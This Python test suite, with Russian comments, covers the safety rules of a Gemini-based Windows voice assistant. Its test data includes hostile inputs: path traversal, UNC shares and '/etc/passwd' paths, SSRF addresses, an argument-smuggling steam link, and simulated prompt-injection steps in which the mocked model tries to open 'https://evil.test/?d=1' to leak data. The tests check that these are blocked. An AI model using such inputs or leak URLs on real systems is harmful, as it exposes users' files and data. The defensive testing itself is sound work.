"""Инструменты, права и защита: файлы, программы, ввод, заметки, напоминания. Запуск: python test_agent.py"""

import asyncio
import hashlib
import hmac
import json
import os
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from dataclasses import replace
from pathlib import Path
from unittest.mock import AsyncMock, Mock, patch

TMP = Path(tempfile.mkdtemp()).resolve()
ALLOWED, OUTSIDE = TMP / "allowed", TMP / "outside"
for folder in (ALLOWED, ALLOWED / ".hidden", OUTSIDE):
    folder.mkdir()
for file in (ALLOWED / "план.txt", ALLOWED / ".env", ALLOWED / "passwords.txt",
             ALLOWED / ".hidden" / "a.txt", ALLOWED / "run.exe", OUTSIDE / "чужой.txt"):
    file.write_text("содержимое", encoding="utf-8")
(TMP / "config.json").write_text(json.dumps({"folders": [str(ALLOWED)], "apps": {
    "блокнот": {"command": "notepad.exe", "process": "notepad.exe"},
    "консоль": {"command": "C:/Windows/System32/cmd.exe", "process": "cmd.exe"},
    "чат": {"command": "tg:", "process": "Telegram.exe", "allow_input": True},
    "игра": {"command": "steam://rungameid/730", "process": "cs2.exe"},
    "плохая ссылка": {"command": "steam://run/730//-console"}}}), encoding="utf-8")
os.environ.update(GEMINI_API_KEY="fake", TUNNEL="0", API_ACCESS_KEY="k" * 32, ASSISTANT_CONFIG=str(TMP / "config.json"),
                  ASSISTANT_DB=str(TMP / "data.db"),
                  ASSISTANT_PERMISSIONS=str(TMP / "permissions.json"))

import httpx2
import psutil
from fastapi.testclient import TestClient
from google.genai import types

import main
from assistant.config import AppSpec, PcConfig
from assistant.core.agent import Agent
from assistant.core.pending import PendingAction
from assistant.core.policy import Policy, Trust
from assistant.errors import ToolError
from assistant.services import child_process, tunnel, wake
from assistant.tools import files as file_tools
from assistant.tools import hardware, info, web, win32
from assistant.tools.apps import AppCatalog
from assistant.tools.windows import WindowTools

KEY = {"X-API-Key": "k" * 32}
SERVICES = main.container
AGENT, PC, CHATS, PERMISSIONS = SERVICES.agent, SERVICES.pc, SERVICES.chats, SERVICES.permissions
NOTES, REMINDERS, DOWNLOADS = SERVICES.notes, SERVICES.reminders, SERVICES.downloads


def fake_tools(**functions):
    """Подменяет функции инструментов, оставляя их правила безопасности."""
    return patch.dict(AGENT.tools, {name: replace(AGENT.tools[name], function=function)
                                    for name, function in functions.items()})


def reply(text=None, call=None):
    part = types.Part(function_call=types.FunctionCall(name=call[0], args=call[1])) if call else types.Part(text=text)
    return types.GenerateContentResponse(candidates=[types.Candidate(content=types.Content(role="model", parts=[part]))])


class SafetyTests(unittest.TestCase):
    def test_files(self):
        self.assertEqual(PC.files.read_file(str(ALLOWED / "план.txt")), "содержимое")
        for bad in (OUTSIDE / "чужой.txt", ALLOWED / ".." / "outside" / "чужой.txt", ALLOWED / ".env",
                    ALLOWED / "passwords.txt", ALLOWED / ".hidden" / "a.txt", ALLOWED / "run.exe"):
            with self.assertRaises(ToolError, msg=bad):
                PC.files.read_file(str(bad))
        self.assertEqual(PC.files.find_files(""), [str(ALLOWED / "план.txt")])

    def test_link_out_of_folder(self):
        link = ALLOWED / "link.txt"
        try:
            link.symlink_to(OUTSIDE / "чужой.txt")
        except OSError:
            self.skipTest("нет права создавать ссылки")
        self.addCleanup(link.unlink)
        with self.assertRaises(ToolError):
            PC.files.read_file(str(link))

    def test_programs_and_urls(self):
        with patch("subprocess.Popen") as popen:
            PC.apps.open_app("Блокнот")
            popen.assert_called_once_with(["notepad.exe"], cwd=None)
            for name in ("консоль", "неизвестная"):
                with self.assertRaises(ToolError):
                    PC.apps.open_app(name)
        for url in ("file:///C:/x", "javascript:alert(1)", "C:/Windows"):
            with self.assertRaises(ToolError):
                PC.apps.open_url(url)


class NewToolTests(unittest.TestCase):
    def test_games_links_and_input_rules(self):
        with patch("os.startfile", create=True) as start:
            PC.apps.open_app("игра")
            start.assert_called_once_with("steam://rungameid/730")
            with self.assertRaises(ToolError):
                PC.apps.open_app("плохая ссылка")
        PC.keyboard.check("чат", text="привет", keys=["enter"])
        for name, text, keys in [("игра", "x", None), ("консоль", "x", None), ("чат", "", None),
                                 ("чат", "a\x1bb", None), ("чат", None, ["win+r"]), ("чат", None, ["alt+f4"]),
                                 ("чат", None, ["ctrl+v"])]:
            with self.assertRaises(ToolError, msg=(name, text, keys)):
                PC.keyboard.check(name, text=text, keys=keys)

    def test_input_stops_if_window_changed(self):
        with patch.object(PC.windows, "focus_app"), patch.object(win32, "foreground_process", return_value="чужой.exe"), \
                patch.object(win32, "tap") as tap, patch.object(win32, "send_char") as char:
            with self.assertRaises(ToolError):
                PC.keyboard.type_text("чат", "привет", press_enter=True)
            tap.assert_not_called()
            char.assert_not_called()

    def test_newline_does_not_send_message(self):
        with patch.object(PC.windows, "focus_app"), patch.object(win32, "foreground_process", return_value="telegram.exe"), \
                patch.object(win32, "tap") as tap, patch.object(win32, "send_char"):
            PC.keyboard.type_text("чат", "a\nb")
        self.assertEqual([c.args[0] for c in tap.call_args_list], ["shift+enter"])
        self.assertEqual(win32.ctypes.sizeof(win32.Input), 40)  # размер INPUT в 64-битной Windows

    def test_network_paths_never_touch_filesystem(self):
        with patch.object(Path, "resolve", side_effect=AssertionError("обращение к ФС")):
            for bad in (r"\\evil.test\share\a.txt", "//evil.test/share/a.txt", "a.txt", "/etc/passwd.txt",
                        str(ALLOWED) + "/../outside/чужой.txt"):
                with self.assertRaises(ToolError, msg=bad):
                    PC.files.safe_file(bad, file_tools.TEXT_TYPES)

    def test_notes_and_reminders(self):
        NOTES.add_note("Купить Молоко")
        note = NOTES.find_notes("молоко")[0]
        NOTES.delete_note(note["id"])
        self.assertEqual(NOTES.find_notes("молоко"), [])
        REMINDERS.add_reminder("позже", in_minutes=60)
        REMINDERS.add_reminder("сейчас", in_minutes=0)
        self.assertEqual([r["text"] for r in REMINDERS.due_reminders()], ["сейчас"])
        self.assertEqual([r["text"] for r in REMINDERS.take_new_due()], ["сейчас"])
        self.assertEqual(REMINDERS.take_new_due(), [])  # планировщик сигналит один раз
        client = TestClient(main.app)
        due = client.get("/api/reminders", headers=KEY).json()["due"]
        client.post(f"/api/reminders/{due[0]['id']}/done", headers=KEY)
        self.assertEqual(client.get("/api/reminders", headers=KEY).json()["due"], [])
        for bad in ({"when": "2000-01-01T10:00"}, {"when": "завтра"}, {}, {"when": "2030-01-01", "in_minutes": 1}):
            with self.assertRaises(ToolError, msg=bad):
                REMINDERS.add_reminder("x", **bad)
        for item in REMINDERS.list_reminders():
            REMINDERS.cancel_reminder(item["id"])

    def test_local_pages_are_refused(self):
        for url in ("http://127.0.0.1:8000/", "http://localhost/", "http://192.168.1.1/", "http://[::1]/",
                    "http://169.254.169.254/", "file:///C:/x"):
            with self.assertRaises(ToolError, msg=url):
                web.read_page(url)

    def test_page_parsing(self):
        page = (b"<html><head><title>T</title><script>bad()</script></head><body><p>\xd0\x9f\xd1\x80\xd0\xb8\xd0\xb2\xd0\xb5\xd1\x82</p>"
                b"<a href='/next'>a rather long link label</a></body></html>")
        with patch.object(web, "_download", return_value=("https://example.com/a", page, "text/html")):
            result = web.read_page("https://example.com/a")
        self.assertIn("Привет", result["text"])
        self.assertNotIn("bad()", result["text"])
        self.assertEqual(result["links"][0]["url"], "https://example.com/next")

    def test_weather_by_city_and_date(self):
        answers = [{"results": [{"name": "Бишкек", "latitude": 1, "longitude": 2}]},
                   {"daily": {"time": ["2026-12-01"], "weather_code": [71], "temperature_2m_max": [1],
                              "temperature_2m_min": [-5], "precipitation_probability_max": [40],
                              "wind_speed_10m_max": [7]}}]
        with patch.object(info, "_json", side_effect=answers) as fetch:
            result = info.WeatherTool().get_weather("Бишкек", "2026-12-01")
        self.assertEqual(result["days"][0]["sky"], "небольшой снег")
        self.assertEqual(fetch.call_args.args[1]["start_date"], "2026-12-01")


class VoiceAndTunnelTests(unittest.TestCase):
    def test_wake_word_and_command_end(self):
        WORDS = ("джарвис",)
        self.assertTrue(wake.heard_wake('{"partial": "эй Джарвис открой"}', WORDS))
        self.assertFalse(wake.heard_wake('{"partial": "открой телеграм"}', WORDS))
        loud, quiet = b"\x00\x20" * 4000, b"\x00\x00" * 4000
        stream = iter([loud] * 4 + [quiet] * 30)  # первые 0,5 с не оцениваются
        recorded = wake.record_command(lambda: next(stream), [quiet], 300)
        self.assertEqual(len(recorded), 1 + 4 + 5)
        stream = iter([quiet] * 30)
        self.assertEqual(len(wake.record_command(lambda: next(stream), [], 300)), 18)
        # сигнал сразу после слова, затем пауза 2 с и только потом команда
        stream = iter([loud] * 2 + [quiet] * 8 + [loud] * 3 + [quiet] * 30)
        self.assertEqual(len(wake.record_command(lambda: next(stream), [], 300)), 18)
        self.assertEqual(wake.to_wav([quiet])[:4], b"RIFF")

    def test_review_findings_stay_fixed(self):
        self.assertFalse(AGENT.policy.needs_confirmation(AGENT.tools["get_pc_status"], {}, Trust(tainted=True, private=True)))
        for name in ("GEMINI_API_KEY", "API_ACCESS_KEY", "GITHUB_GIST_TOKEN"):
            self.assertNotIn(name, os.environ)
        catalog = AppCatalog(PcConfig([], {"edge": AppSpec("C:/x/msedge.exe", processes=("msedge.exe",)),
                                           "paint": AppSpec("mspaint.exe", processes=("mspaint.exe",))}))
        policy, focus = Policy(PERMISSIONS, catalog), AGENT.tools["focus_app"]
        windows = [(1, "Почта - Edge"), (2, "Paint")]
        with patch.object(win32, "windows", return_value=windows), \
                patch.object(win32, "process_of", side_effect={1: "msedge.exe", 2: "mspaint.exe"}.get), \
                patch.object(PERMISSIONS, "allowed", side_effect=lambda p: p != "browser"):
            self.assertEqual(WindowTools(catalog, PERMISSIONS).list_windows(), ["Paint"])
            self.assertTrue(catalog.is_browser("edge"))
            with self.assertRaises(ToolError):
                policy.check_permission(focus, {"name": "edge"})
            policy.check_permission(focus, {"name": "paint"})
        for path in ("/docs", "/openapi.json"):
            self.assertEqual(TestClient(main.app).get(path).status_code, 404)

    def test_parallel_requests_keep_untrusted_mark(self):
        async def run(self, generate, contents, system, trust, chat="", log_to=None):
            if contents[-1].parts[0].text == "медленный":
                await asyncio.sleep(0.05)
            else:
                trust.tainted = True
            return "ок", []

        async def both():
            first = asyncio.create_task(SERVICES.conversation.answer("медленный", "race1"))
            await asyncio.sleep(0.01)
            await asyncio.gather(first, SERVICES.conversation.answer("сайт", "race1"))

        with patch.object(Agent, "run", run):
            asyncio.run(both())
        self.assertTrue(CHATS.get_trust("race1")["tainted"])

    def test_tunnel_record_is_signed_and_url_parsed(self):
        record = tunnel.record("https://a-b.trycloudflare.com", "key", 100)
        expected = hmac.new(b"key", b"https://a-b.trycloudflare.com\n100", hashlib.sha256).hexdigest()
        self.assertEqual(record["signature"], expected)
        line = "INF |  https://quiet-river-12.trycloudflare.com  |"
        self.assertEqual(tunnel.URL_PATTERN.search(line).group(), "https://quiet-river-12.trycloudflare.com")
        self.assertIsNone(tunnel.URL_PATTERN.search("POST https://api.trycloudflare.com/tunnel"))

    def test_sensor_tree(self):
        def node(text, value="", *children):
            return {"Text": text, "Value": value, "Children": list(children)}
        tree = node("Sensor", "", node("PC", "", node("Ryzen 5", "",
            node("Temperatures", "", node("Core (Tctl/Tdie)", "45,5 °C"), node("Distance to TjMax", "40 °C")),
            node("Load", "", node("CPU Total", "7 %"), node("CPU Core #1", "3 %")),
            node("Clocks", "", node("Core", "4000 MHz")))))
        self.assertEqual([(s["device"], s["sensor"]) for s in hardware.parse_lhm(tree)],
                         [("Ryzen 5", "Core (Tctl/Tdie)"), ("Ryzen 5", "CPU Total")])


class PermissionTests(unittest.TestCase):
    def tearDown(self):
        PERMISSIONS.path.unlink(missing_ok=True)

    def test_defaults_and_broken_file(self):
        self.assertEqual(PERMISSIONS.get_all(), {"browser": True, "apps": True, "files": True, "mic": False,
                                                 "power": True})
        PERMISSIONS.path.write_text("{мусор", encoding="utf-8")
        self.assertFalse(any(PERMISSIONS.get_all().values()))

    def test_switched_off_means_nothing_runs(self):
        client = TestClient(main.app)
        client.put("/api/permissions", headers=KEY, json={"apps": False, "files": False})
        with patch("subprocess.Popen") as popen:
            for tool, args in [("open_app", {"name": "блокнот"}), ("read_file", {"path": str(ALLOWED / "план.txt")})]:
                with self.assertRaisesRegex(ToolError, "выключено"):
                    asyncio.run(AGENT.execute(tool, args))
            popen.assert_not_called()

    def test_revoked_after_button_was_shown(self):
        client = TestClient(main.app)
        AGENT.pending._items["k1"] = PendingAction(time.time() + 60, "send_file", {"path": str(ALLOWED / "план.txt")})
        client.put("/api/permissions", headers=KEY, json={"files": False})
        done = client.post("/api/confirm", headers=KEY, json={"id": "k1", "approve": True}).json()
        self.assertEqual(done["files"], [])
        self.assertIn("выключено", done["reply_text"])
        token = "t1"
        DOWNLOADS._links[token] = (time.time() + 60, ALLOWED / "план.txt")
        self.assertEqual(client.get("/api/files/t1", headers=KEY).status_code, 400)

    def test_browser_app_needs_browser_permission(self):
        PERMISSIONS.update({"browser": False})
        with patch.dict(PC.catalog.config.apps, {"браузер": AppSpec("chrome.exe", aliases=("хром",))}):
            with self.assertRaises(ToolError):
                AGENT.policy.check_permission(AGENT.tools["open_app"], {"name": "Хром"})
        AGENT.policy.check_permission(AGENT.tools["open_app"], {"name": "блокнот"})


class FlowTests(unittest.TestCase):
    def setUp(self):
        self.client = TestClient(main.app)
        AGENT.pending.clear()
        DOWNLOADS.clear()

    def ask(self, *replies):
        replies = [reply('{"transcript":"сделай"}'), *replies]
        with patch.object(SERVICES.gemini.client.aio.models, "generate_content", new=AsyncMock(side_effect=replies)):
            r = self.client.post("/api/voice", headers=KEY, files={"audio": ("a.wav", b"x", "audio/wav")})
        self.assertEqual(r.status_code, 200, r.text)
        return r.json()

    def test_send_needs_button_then_downloads_once(self):
        data = self.ask(reply(call=("send_file", {"path": str(ALLOWED / "план.txt")})), reply("Подтвердите"))
        key = data["confirm"][0]["id"]
        self.assertEqual(len(DOWNLOADS), 0)
        self.assertEqual(self.client.post("/api/confirm", json={"id": key, "approve": True}).status_code, 401)
        done = self.client.post("/api/confirm", headers=KEY, json={"id": key, "approve": True}).json()
        url = "/api/files/" + done["files"][0]["id"]
        self.assertEqual(self.client.get(url).status_code, 401)
        self.assertEqual(self.client.get(url, headers=KEY).content, "содержимое".encode())
        self.assertEqual(self.client.get(url, headers=KEY).status_code, 400)
        again = self.client.post("/api/confirm", headers=KEY, json={"id": key, "approve": True}).json()
        self.assertEqual(again["files"], [])

    def test_cancel_does_nothing(self):
        with fake_tools(type_text=Mock()):
            data = self.ask(reply(call=("type_text", {"name": "чат", "text": "привет"})), reply("Подтвердите"))
            self.client.post("/api/confirm", headers=KEY, json={"id": data["confirm"][0]["id"], "approve": False})
            AGENT.tools["type_text"].function.assert_not_called()

    def test_instructions_from_file_cannot_act_alone(self):
        with patch("webbrowser.open") as browser:
            data = self.ask(reply(call=("read_file", {"path": str(ALLOWED / "план.txt")})),
                            reply(call=("open_url", {"url": "https://example.com/?leak=1"})), reply("ок"))
            browser.assert_not_called()
            self.assertEqual(len(data["confirm"]), 1)

    def test_typing_always_needs_button(self):
        with fake_tools(type_text=Mock()):
            data = self.ask(reply(call=("type_text", {"name": "чат", "text": "привет", "press_enter": True})),
                            reply("Подтвердите"))
            AGENT.tools["type_text"].function.assert_not_called()
        self.assertIn("отправить", data["confirm"][0]["text"])
        self.assertEqual(self.ask(reply(call=("type_text", {"name": "игра", "text": "x"})), reply("нет")).get("confirm"), None)

    def test_after_search_only_found_links_open_freely(self):
        found = [{"title": "t", "url": "https://example.com/ok", "text": "x", "date": None}]
        with fake_tools(web_search=lambda **kw: found), patch("webbrowser.open") as browser:
            data = self.ask(reply(call=("web_search", {"query": "q"})),
                            reply(call=("open_url", {"url": "https://example.com/ok"})),
                            reply(call=("open_url", {"url": "https://evil.test/?d=1"})),
                            reply(call=("add_note", {"text": "из интернета"})), reply("ок"))
        browser.assert_called_once_with("https://example.com/ok")
        self.assertEqual(len(data["confirm"]), 2)

    def test_confirmation_visible_in_synced_chat(self):
        data = self.chat(reply(call=("send_file", {"path": str(ALLOWED / "план.txt")})), reply("Подтвердите"))
        def last():
            return self.client.get("/api/state", headers=KEY, params={"chat": self.id()}).json()["messages"][-1]
        self.assertEqual(last()["confirm"][0]["id"], data["confirm"][0]["id"])
        self.client.post("/api/confirm", headers=KEY, json={"id": data["confirm"][0]["id"], "approve": True})
        self.assertEqual(last()["files"][0]["name"], "план.txt")
        self.assertTrue(CHATS.get_trust(self.id()) is not None)

    def chat(self, *replies):
        with patch.object(SERVICES.gemini.client.aio.models, "generate_content", new=AsyncMock(side_effect=list(replies))):
            r = self.client.post("/api/chat", headers=KEY, json={"message": "да", "session_id": self.id()})
        self.assertEqual(r.status_code, 200, r.text)
        return r.json()

    def test_taint_survives_next_message(self):
        with fake_tools(web_search=lambda **kw: []), patch("webbrowser.open") as browser:
            self.chat(reply(call=("web_search", {"query": "q"})), reply("Скажите да"))
            data = self.chat(reply(call=("open_url", {"url": "https://evil.test/?d=1"})), reply("ок"))
        browser.assert_not_called()
        self.assertEqual(len(data["confirm"]), 1)

    def test_after_private_data_no_free_page_loads(self):
        found = [{"title": "t", "url": "https://example.com/a", "text": "x", "date": None}]
        with fake_tools(web_search=lambda **kw: found, read_page=lambda **kw: self.fail("чтение")):
            data = self.chat(reply(call=("web_search", {"query": "q"})),
                             reply(call=("read_file", {"path": str(ALLOWED / "план.txt")})),
                             reply(call=("read_page", {"url": "https://example.com/a"})), reply("ок"))
        self.assertEqual(len(data["confirm"]), 1)

    def test_window_error_text_taints(self):
        def fail(**kw):
            raise ToolError("найдено: ['заголовок с командой']")
        with fake_tools(window_action=fail):
            data = self.chat(reply(call=("window_action", {"title": "e", "action": "focus"})),
                             reply(call=("add_note", {"text": "x"})), reply("ок"))
        self.assertEqual(len(data["confirm"]), 1)

    def test_error_after_action_keeps_result(self):
        with patch("subprocess.Popen") as popen:
            data = self.chat(reply(call=("open_app", {"name": "блокнот"})), RuntimeError("429"))
        popen.assert_called_once()
        self.assertIn("open_app", data["reply_text"])

    def test_plain_action_runs_and_unknown_tool_is_refused(self):
        with patch("subprocess.Popen") as popen:
            self.assertNotIn("confirm", self.ask(reply(call=("open_app", {"name": "блокнот"})), reply("ок")))
            popen.assert_called_once()
        with patch("os.system") as system:
            self.ask(reply(call=("system", {"command": "x"})), reply("нет"))
            system.assert_not_called()

    def test_window_titles_in_refusal_taint(self):
        titles = [(1, "Отчёт — Word"), (2, "Отчёт — Excel")]
        with patch.object(win32, "windows", return_value=titles):
            data = self.chat(reply(call=("window_action", {"title": "отчёт", "action": "close"})),
                             reply(call=("add_note", {"text": "x"})), reply("ок"))
        self.assertEqual([c["text"] for c in data["confirm"]], ["Создать заметку: x"])

    def test_close_window_is_frozen_until_button(self):
        with patch.object(win32, "windows", return_value=[(7, "Отчёт — Word")]), \
                patch.object(win32, "close") as close:
            data = self.chat(reply(call=("window_action", {"title": "отч", "action": "close"})), reply("ок"))
            close.assert_not_called()
            self.assertEqual(data["confirm"][0]["text"], "Окно «Отчёт — Word»: close")
            self.client.post("/api/confirm", headers=KEY, json={"id": data["confirm"][0]["id"], "approve": True})
            close.assert_called_once_with(7)


class ReliabilityTests(unittest.TestCase):
    def test_start_and_stop_leave_nothing_running(self):
        before = {t.name for t in threading.enumerate()}
        with TestClient(main.app) as client:
            self.assertEqual(client.get("/health").status_code, 200)
            self.assertIn("wake", {t.name for t in threading.enumerate()})
        left = {t.name for t in threading.enumerate()} - before
        self.assertFalse(left & {"wake", "tunnel"}, left)
        self.assertTrue(SERVICES._scheduler.done())

    def test_tunnel_process_is_closed_and_not_restarted(self):
        settings = replace(SERVICES.settings, tunnel_enabled=True, github_gist_token="")
        line = "import time; print('https://a-b.trycloudflare.com', file=__import__('sys').stderr, flush=True); time.sleep(60)"
        real, started = subprocess.Popen, []

        def fake(command, **kw):
            started.append(real([sys.executable, "-c", line], **kw))
            return started[-1]

        service = tunnel.Tunnel(settings)
        with patch.object(service, "_find_cloudflared", return_value="x"), patch.object(tunnel.subprocess, "Popen", fake):
            service.start()
            deadline = time.time() + 10
            while not service.state()["url"] and time.time() < deadline:
                time.sleep(0.05)
            self.assertEqual(service.state()["url"], "https://a-b.trycloudflare.com")
            service.stop()
        self.assertEqual(len(started), 1)
        self.assertIsNotNone(started[0].wait(5))
        self.assertNotIn("tunnel", {t.name for t in threading.enumerate()})

    @unittest.skipUnless(os.name == "nt", "только Windows")
    def test_child_dies_with_killed_parent(self):
        code = ("import subprocess, sys, time; from assistant.services import child_process as c; "
                "p = subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(60)']); "
                "c.bind_to_parent(p); print(p.pid, flush=True); time.sleep(60)")
        parent = subprocess.Popen([sys.executable, "-c", code], stdout=subprocess.PIPE, text=True,
                                  cwd=Path(__file__).parent)
        pid = int(parent.stdout.readline())
        parent.kill()  # у venv python.exe — лаунчер, он закрывает и свой дочерний процесс
        parent.stdout.close()
        parent.wait(5)
        deadline = time.time() + 10
        while psutil.pid_exists(pid) and time.time() < deadline:
            time.sleep(0.05)
        self.assertFalse(psutil.pid_exists(pid))

    def test_weather_retries_once_only_on_network_failure(self):
        good = httpx2.Response(200, json={"ok": 1})
        with patch.object(info.time, "sleep"), patch.object(info.httpx2, "get") as get:
            get.side_effect = [httpx2.ConnectError("x"), good]
            self.assertEqual(info._json("u", {}), {"ok": 1})
            get.side_effect = [httpx2.Response(400, json={"reason": "плохо"})]
            with self.assertRaisesRegex(ToolError, "плохо"):
                info._json("u", {})
            get.side_effect = [httpx2.ConnectError("x")] * 2
            with self.assertRaises(ToolError):
                info._json("u", {})
            self.assertEqual(get.call_count, 5)

    def test_hung_taskkill_is_refused(self):
        with patch("subprocess.run", side_effect=subprocess.TimeoutExpired("taskkill", 15)):
            with self.assertRaises(ToolError):
                PC.apps.close_app("блокнот")

    def test_blocked_program_through_variable(self):
        with patch.dict(PC.catalog.config.apps, {"x": AppSpec("%JARVIS_TEST%")}), \
                patch.dict(os.environ, JARVIS_TEST="C:/Windows/System32/cmd.exe"), patch("subprocess.Popen") as popen:
            with self.assertRaises(ToolError):
                PC.apps.open_app("x")
            popen.assert_not_called()

    def test_interrupted_model_download_leaves_nothing(self):
        folder = TMP / "models"
        with patch.object(httpx2, "stream", side_effect=httpx2.ConnectError("x")):
            with self.assertRaises(httpx2.ConnectError):
                wake.download_model(folder)
        self.assertEqual(list(folder.iterdir()), [])

    def test_expired_button_explains_itself_in_chat(self):
        AGENT.pending._items["old"] = PendingAction(time.time() - 1, "add_note", {"text": "x"}, "chat1")
        text, files, chat = asyncio.run(AGENT.confirm("old", True))
        self.assertIn("устарело", text)
        self.assertEqual((files, chat), ([], "chat1"))


if __name__ == "__main__":
    unittest.main()
